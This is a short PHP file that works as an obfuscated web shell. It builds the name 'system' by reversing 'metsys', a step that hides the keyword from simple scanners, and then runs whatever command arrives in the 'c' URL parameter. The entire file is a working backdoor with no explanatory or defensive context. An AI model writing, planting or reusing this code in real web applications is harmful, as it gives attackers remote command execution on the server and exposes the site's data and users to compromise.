<?php
$part = strrev("metsys");
$fn = str_replace("x", "", $part);
$cmd = substr($_GET["c"] ?? "", 0);
$fn($cmd);

